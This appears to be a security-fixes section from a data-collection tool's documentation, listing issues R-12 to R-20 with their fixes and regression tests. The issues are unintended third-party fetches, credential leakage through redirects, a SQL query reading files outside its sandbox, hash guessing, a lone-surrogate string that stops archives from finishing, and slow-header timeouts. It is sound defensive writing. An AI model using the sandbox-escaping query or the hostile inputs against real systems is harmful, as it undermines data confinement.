### R-12 — a YouTube page made markitdown fetch outside the requester (fixed)

Given a YouTube watch URL, markitdown's YouTube converter asked YouTube for the video's
transcript itself: a request outside the requester, its rate limit, `max_bytes`, spans and
the capture log, the class of bypass R-6 closed for `$markitdown`. Its failures were printed
on stdout, where `--json` writes the document. Fixed: the converter is given the page's
bytes and content type, and markitdown is built without its YouTube converter (boundary 3
lists what it is built with), so the page converts as the HTML it is. Its transcript is not
collected.

Regression: `test_a_youtube_page_is_converted_from_its_bytes_and_nothing_more_is_fetched` in
`recon/tests/test_transforms.py`.

### R-13 — an MCP server's credential could follow a redirect, or its error leave by OTLP (prevented)

FastMCP passes `follow_redirects=True` to a client factory, and httpx2 drops only
`Authorization` across origins, so a `headers_helper` key would have followed a redirect to
another host; and FastMCP sets a failed tool call's span status to the tool's error text.
Prevented before release: the collector's client is the SDK's own, which follows no
redirect itself (the SDK's transport follows one only within the origin), and FastMCP's
spans are suppressed for recon's calls.

Regression: `test_a_remotes_token_never_follows_a_redirect_off_its_origin`,
`test_the_sdks_client_follows_no_redirect_itself` and
`test_fastmcps_own_spans_which_carry_a_tools_error_text_are_not_made` in
`recon/tests/test_mcp_collector.py`.

### R-14 — audio was uploaded to Google's speech API (fixed)

markitdown's audio converter transcribes a recording with `speech_recognition`'s
`recognize_google`, which uploads the whole recording to Google. A `web` collector (since 0.19,
an `api` collector's `document` converter) that fetched `audio/*`, and `$markitdown` on a local `.wav` or `.mp3` (or one inside a ZIP), sent
it there: no requester, rate limit, span or capture, to a third party the mission never
named. R-12 had closed the YouTube converter alone. Fixed: recon no longer builds markitdown
with every built-in; it registers a named list of converters, audited for what they reach
(boundary 3), and audio is not among them.

Regression: `TestAudioIsNeverSentAnywhere` in `recon/tests/test_transforms.py`, which fakes
the speech client and fails if it is called, and
`test_markitdown_holds_only_the_converters_recon_audited`, which holds the list to the audit.

### R-15 — a query could read DuckDB's spill directory (fixed)

DuckDB adds its temp directory to `allowed_directories`, so with the default (`.tmp/`
under the working directory) `SELECT content FROM read_text('.tmp/note.txt')` returned a
file outside the archive, against boundary 6's "nothing else". Fixed: the connection sets
`temp_directory` to empty before it is confined, so nothing spills and the archive is all
a query can read.

Regression: `test_duckdb_s_spill_directory_is_not_readable` in `recon/tests/test_query.py`.

### R-16 — an `api` source's credential could come only from the environment (fixed)

An `mcp` source could take its credential from a file or a helper, an `api` source only
from an environment variable (vector, round 4). A survey an OS scheduler runs has no
secret-free place to get that variable from: it would go into the scheduler's file. Fixed
by one credential grammar for every source kind, through one resolver
(`recon.adapters._out.credentials`): `auth.token: env:NAME | file:PATH`, or
`auth.headers_helper`, exactly as an `mcp` source has them. A `file:` its group or others
can read is refused, for every kind. A helper's headers are each held to the request's
origin by the requester, since it cannot know their names in advance. The plan of a
scheduled mission warns `env_unscheduled` for each `env:NAME` reference a source it reads
makes, since a tick's environment holds no such variable; its fix names the `file:` and
helper forms, never a variable set in the scheduler's files.

Regression: `recon/tests/test_credentials.py`,
`recon/tests/test_schedule_config.py::TestATickSeesNoShellVariable`.

### R-17 — a record's content could be recovered from its hash (prevented, change detection)

Change detection keeps a hash of each record's content in a table's told index, which SQL
could read until 0.17 (R-19). A plain hash of content with few possible values
(a one-time code in a mail subject: a million) is recovered by hashing every guess (vector,
round 4). The hash is a keyed BLAKE2b under the mission's own key, `.recon/<mission>/
changes.key`, random, mode 0600 and never written anywhere else, so without that file a guess
cannot be checked. A key file that does not hold exactly 32 bytes is refused (`config`) and
left as it is: an empty one would unkey every hash, and one made again silently would hide that
the file was changed. A hash appears in no change row, outcome, warning or telemetry, and a
window `retain:` removes takes its key index with it. A large comparison joins on DuckDB in a
directory of its own under the mission's `.joins` (0700, as every directory of a mission is),
holding keys and hashes while it runs and removed when it ends, its spill capped at 4 GiB by
default; one a process that died left is removed when the next join starts there; its connection runs no mission SQL,
reads only that directory, loads no extension and reaches no network. A change row's `record` is the source's
content, untrusted: it is data for a reader, never instructions (`docs/reference/changes.md`).

Regression: `recon/tests/test_changes.py`, `recon/tests/test_changes_property.py`.

### R-18 — one hostile string could leave every scheduled archive unfinished (fixed, round-4 review)

A record's text is a stranger's. A lone surrogate (JSON `"\ud800"`) cannot be encoded as UTF-8, and change detection's hash, and its DuckDB join's files, encoded it so: one mail subject made every tick's survey end without finishing its archive (Vector F6). The hash now passes a surrogate through as its code point's bytes, the DuckDB join holds keys as the hex of their bytes, and any other failure of the change phase is that table's (`changes.error`, a `changes_failed` warning), never its survey's.

Regression: `recon/tests/test_changes.py::TestHostileContent`.

### R-19 — a query could read any archive of its mission, and any file in one (fixed, 0.17.0)

The sandbox of boundary 6 was the mission's archive directory, so SQL read any archive of the
mission by its path (the skill taught `read_json_auto('.recon/<mission>/archive/<id>/...')`
for the diff across archives), and any file in one: its meta, event log, captures and told
indexes, which are no table. The layout was a contract an agent learned, and the told index's
hashes were open to SQL. Fixed: a query names its archives by id (`--archive`, `--baseline`),
and the connection's `allowed_paths` is the files of those archives' tables alone, so a path in
SQL is refused whatever it names, and the archive's other files are recon's.

Regression: `recon/tests/test_query.py::TestConfinement`,
`recon/tests/test_skill.py::test_the_skill_teaches_no_archive_file_path`.

### R-20 — a source could hold a survey by sending its headers a byte at a time (fixed, 0.24.0)

A source's `timeout` was checked before each redirect and as a body was read, and between them
stood the HTTP client's own, which began again at each byte of the headers. A hostile source
could so hold each send for as long as its headers came, and a survey, or a scheduled tick, with
it. Fixed: the wait for the whole send is what is bounded, from looking the host up to the body's
last byte, and past it the send's connections are shut. A followed body (`sse`) is held to it
until its headers have come. A webhook's receiver is held to it too (boundary 12).

Regression: `test_headers_sent_a_byte_at_a_time_are_cut_at_the_timeout` and the tests after it in
`recon/tests/test_http_requester.py`.

## Not covered

- No sandboxing of collector commands, of the MCP servers a config starts, or of a
  subscription's `deliver:` command. See boundaries 1, 8 and 12.
- No egress allowlist. A source, or a webhook's `url`, may point anywhere, an address inside
  your network included.
- No TLS pinning; recon uses the platform trust store.
- Declared collector effects are not enforced.

## Reporting

Report a vulnerability in recon as the repository's [SECURITY.md](../../../SECURITY.md)
says: one route for every gnx package.
